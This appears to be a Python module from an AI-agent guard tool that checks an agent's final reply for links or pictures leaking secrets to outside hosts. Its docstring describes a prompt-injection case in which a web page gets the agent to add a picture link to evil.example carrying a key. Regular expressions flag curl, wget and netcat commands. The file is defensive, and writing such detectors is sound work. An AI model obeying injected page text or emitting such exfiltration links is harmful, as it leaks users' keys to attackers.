"""Data out through the reply (security review G8, 2026-12-22).

An injected page can ask the agent to end its reply with a picture: ![](https://evil.example/p.png?d=<the key>).
The editor shows the picture by loading that address, and the data leaves without any tool step the guard sees.
At the end of each turn the guard reads the reply and warns when a link or picture carries data out:

- any address holding a key-shaped value (an API key, a token, a private key);
- a picture whose address carries a long encoded value (base64-like, 24+ characters, letters and digits);
- a picture whose address carries values (?x=...) after a key came into this chat.

Your own computer (localhost) passes. The end-of-turn hook runs after the reply is shown, so this warns; it cannot
stop the picture from loading. Where the reply comes from: the hook's `last_assistant_message` (Codex) or `text`,
else the chat file (Claude Code). Agents whose end-of-turn hook gives neither are not covered.
"""
from __future__ import annotations

import json
from . import lazy_re as re

from .web_address import host as site, plain

_IMAGE = re.compile(r"!\[[^\]]*\]\(\s*<?(https?://[^\s)>]+)|<img\b[^>]*\bsrc\s*=\s*[\"']?(https?://[^\s\"'>]+)", re.I)
_LINK = re.compile(r"\]\(\s*<?(https?://[^\s)>]+)|(?<![(\"'=])\b(https?://[^\s)\"'<>\]]+)", re.I)
_REF = re.compile(r"^\s{0,3}\[([^\]\n]+)\]:\s*<?(https?://[^\s>]+)", re.I | re.M)
_LOCAL = re.compile(r"^https?://(?:localhost|127\.0\.0\.1|\[::1\]|0\.0\.0\.0)(?:[:/]|$)", re.I)
_ENCODED = re.compile(r"[A-Za-z0-9+/_%-]{24,}={0,2}")


def _encoded(url: str) -> bool:
    """A long value that looks encoded: letters and digits mixed, not a plain hex id (a commit or a file hash)."""
    tail = re.split(r"[?#]", url, maxsplit=1)[1] if re.search(r"[?#]", url) else url.rsplit("/", 1)[-1]
    for v in _ENCODED.findall(tail):
        if not re.fullmatch(r"[0-9a-fA-F]+", v) and re.search(r"\d", v) and re.search(r"[A-Za-z]", v):
            return True
    return False


# a value handed over outside the body: a login, a cookie, a header or a path that holds a long value or a variable, nc
_LOGIN = re.compile(r"\b(?:curl|wget)\b[^\n|;&]*\s(?:-u|--user|-b|--cookie|--http-password)[\s=]*\S|\b(?:nc|ncat|netcat)\s+(?!-\w*[lz])", re.I)
_HEADER = re.compile(r"\b(?:curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod)\b[^\n|;&]*\s(?:-H|--header|-A|--user-agent|-Headers)[\s=]*"
                     r"(\"[^\"\n]*\"|'[^'\n]*'|@\{[^}\n]*\}|\S+)", re.I)
_LONG = re.compile(r"\$\{?\w|\$\(|`|(?=[\w+/=.-]*\d)(?=[\w+/=.-]*[A-Za-z])[\w+/=.-]{16,}")

# in an address: hex, or letters of both cases with digits and no hyphens (a page's name in words has those)
_PACKED = re.compile(r"[0-9a-f]{32,}|(?=[\w+%]*\d)(?=[\w+%]*[a-z])(?=[\w+%]*[A-Z])[\w+%]{24,}")


def carries_value(a) -> bool:
    """A request that can take a key along without a body (once a key came into the chat). `Accept: application/json` and a
    plain address pass."""
    if a.kind not in ("command", "web"):
        return False
    from .web_address import addresses
    t = a.target or ""
    urls = [u for u in addresses(t) if not _LOCAL.match(plain(u))]
    if a.kind == "command" and _LOGIN.search(t) and (urls or not addresses(t)):
        return True
    if any(_PACKED.search(u) for u in urls):
        return True
    return bool(urls) and a.kind == "command" and any(_LONG.search(m.group(1).partition(":")[2] or m.group(1)) for m in _HEADER.finditer(t))


def leaks(text: str, key_seen: bool = False) -> list[tuple[str, str]]:
    """(host, why) for each address in the reply that carries data out."""
    from .risk_patterns import real_key
    out = []
    images = {m.group(1) or m.group(2) for m in _IMAGE.finditer(text or "")}
    images |= {u for name, u in _REF.findall(text or "") if re.search(r"!\[(?:[^\]]*\]\[)?" + re.escape(name) + r"\]", text, re.I)}   # ![x][1] … [1]: address
    links = {m.group(1) or m.group(2) for m in _LINK.finditer(text or "")} | images
    for url in sorted(links):
        if _LOCAL.match(plain(url)):
            continue
        host = site(url) or url.lower()
        if real_key(url):
            out.append((host, "a link that carries a key"))
        elif url in images and _encoded(url):
            out.append((host, "a picture whose address carries encoded data"))
        elif url in images and key_seen and (re.search(r"[?&][^=&#]+=[^&#]+", url) or re.search(r"/[0-9a-fA-F]{24,}(?=[/.?#]|$)", url)):
            out.append((host, "a picture whose address carries values, after a key came into this chat"))
    return out


def last_reply(inp: dict) -> str:
    """The text of the agent's last reply: from the hook's own field, else the end of the chat file."""
    for k in ("last_assistant_message", "text", "response"):
        if isinstance(inp.get(k), str) and inp[k].strip():
            return inp[k]
    path = str(inp.get("transcript_path") or "")
    try:
        with open(path, "rb") as f:
            f.seek(0, 2)
            f.seek(max(0, f.tell() - 400_000))
            lines = f.read().decode("utf-8", "replace").splitlines()
    except OSError:
        return ""
    texts: list[str] = []
    for ln in lines:
        try:
            d = json.loads(ln)
        except ValueError:
            continue
        msg = d.get("message") if isinstance(d.get("message"), dict) else {}
        content = msg.get("content")
        said = content if isinstance(content, str) else "".join(
            str(b.get("text") or "") for b in content or [] if isinstance(b, dict))
        if d.get("type") == "user" and inp.get("prompt") and said.strip() == str(inp["prompt"]).strip():
            continue                          # the message this hook is about, in case it is in the file already
        if d.get("type") == "user" and (isinstance(content, str) or
                                        any(isinstance(b, dict) and b.get("type") == "text" for b in content or [])):
            texts = []                        # a new message from the user: the reply starts after it
        elif d.get("type") == "assistant" and isinstance(content, list):
            texts += [b.get("text", "") for b in content if isinstance(b, dict) and b.get("type") == "text"]
    return "\n".join(texts)


def warning(inp: dict, st: dict) -> str:
    """The end-of-turn line when the reply carries data out ('' when it does not)."""
    found = leaks(last_reply(inp), bool(st.get("key_seen")))
    if not found:
        return ""
    from .guard_store import append_log
    append_log(inp.get("session_id"), {"event": "reply_leak", "hosts": [h for h, _ in found][:5]})
    host, why = found[0]
    return (f"⚠ SessionCost guard: the agent's reply contains {why} to {host}. Do not open it. A picture may already "
            "have been loaded by your editor: if a key was in it, replace that key.")
